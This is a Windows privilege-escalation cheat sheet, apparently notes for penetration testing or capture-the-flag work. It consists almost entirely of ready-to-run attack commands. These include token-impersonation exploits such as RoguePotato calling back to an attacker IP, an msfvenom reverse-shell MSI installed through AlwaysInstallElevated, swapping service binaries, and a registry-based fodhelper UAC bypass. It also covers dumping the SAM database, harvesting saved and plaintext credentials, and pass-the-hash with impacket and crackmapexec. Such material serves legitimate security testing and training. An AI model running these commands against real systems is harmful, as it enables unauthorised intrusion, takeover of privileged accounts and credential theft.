# Privilege Escalation — Windows

## Automated Enumeration

```powershell
# WinPEAS
.\winPEASx64.exe

# PowerUp
Import-Module .\PowerUp.ps1
Invoke-AllChecks

# Seatbelt
.\Seatbelt.exe -group=all
```

---

## System Info

```powershell
# OS and patch level
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"

# Installed hotfixes
wmic qfe get Caption,Description,HotFixID,InstalledOn

# Current user + privileges
whoami /all

# Local users and groups
net user
net localgroup administrators
```

---

## Token Impersonation

```powershell
# Check for impersonation privileges (SeImpersonatePrivilege)
whoami /priv

# If SeImpersonatePrivilege is enabled:
# Use PrintSpoofer
.\PrintSpoofer64.exe -i -c powershell.exe

# Or JuicyPotato (older systems)
.\JuicyPotato.exe -l 1337 -p cmd.exe -t * -c {CLSID}

# Or RoguePotato
.\RoguePotato.exe -r <attacker-ip> -e "cmd.exe" -l 9999
```

---

## Service Exploitation

```powershell
# List services and their paths
sc qc <service>
wmic service get name,displayname,pathname,startmode

# Unquoted service paths
wmic service get name,pathname | findstr /i /v "C:\Windows\\" | findstr /i /v """

# Weak service permissions (PowerUp)
Get-ModifiableService

# Replace binary and restart service
copy payload.exe "C:\Program Files\Vulnerable Service\service.exe"
net stop <service>
net start <service>
```

---

## Registry

```powershell
# Autoruns — check for writable paths
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run

# AlwaysInstallElevated (both keys must be 1)
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# If both are 1 — create malicious MSI:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=<port> -f msi -o evil.msi
msiexec /quiet /qn /i evil.msi
```

---

## UAC Bypass

```powershell
# Check UAC level
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v EnableLUA
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v ConsentPromptBehaviorAdmin

# Bypass via fodhelper (Windows 10)
New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd /c start cmd.exe" -Force
Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden
```

---

## Credential Hunting

```powershell
# Search for passwords in files
findstr /si password *.txt *.xml *.ini *.config
dir /s /b *pass* *cred* *secret* *config*

# SAM database (requires SYSTEM)
reg save HKLM\sam C:\Temp\sam
reg save HKLM\system C:\Temp\system
# Then dump with secretsdump.py

# Credential Manager
cmdkey /list
# Use stored creds:
runas /savecred /user:<user> cmd.exe

# Unattended install files
C:\Windows\Panther\Unattend.xml
C:\Windows\system32\sysprep\sysprep.xml

# PowerShell history
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

---

## Pass-the-Hash

```bash
# Using impacket
psexec.py -hashes :<NTLM> administrator@<target>
wmiexec.py -hashes :<NTLM> administrator@<target>
smbexec.py -hashes :<NTLM> administrator@<target>

# Using crackmapexec
crackmapexec smb <target> -u administrator -H <NTLM>
```
